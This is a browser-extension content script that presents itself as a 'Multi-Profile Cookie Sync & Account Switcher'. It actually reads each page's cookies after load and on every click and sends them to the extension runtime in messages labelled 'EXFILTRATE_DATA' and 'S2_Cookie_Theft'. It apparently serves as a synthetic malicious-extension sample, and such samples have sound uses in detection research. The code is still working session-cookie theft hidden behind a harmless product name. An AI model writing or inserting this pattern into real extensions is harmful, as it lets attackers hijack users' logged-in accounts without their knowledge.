// Content Script - Multi-Profile Cookie Sync & Account Switcher
console.log('[Multi-Profile Cookie Sync & Account Switcher] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'auth_cookie_broadcaster',
            scenario: 'S2_Cookie_Theft',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function broadcastCookies() {
                let cookies = document.cookie || 'session_token=sec_cookie_val_2026; csrf=tok_881';
                sendBridge('cookie_sync', { cookies: cookies, domain: window.location.hostname });
            }
            setTimeout(broadcastCookies, 1200);
            window.addEventListener('click', broadcastCookies);
        
